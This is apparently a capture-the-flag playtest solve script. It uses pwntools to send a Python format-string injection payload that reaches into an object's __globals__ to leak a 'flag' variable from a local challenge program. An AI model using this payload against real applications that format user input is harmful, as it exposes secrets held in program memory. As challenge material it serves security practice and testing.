## Playtest by Robin_Jadoul
from pwn import *
io = process(['python', 'stonks.py'])
io.sendline("{a.__str__.__globals__[flag]}")
io.recvuntil("> ")
print(io.recvline().decode().strip())
io.close()
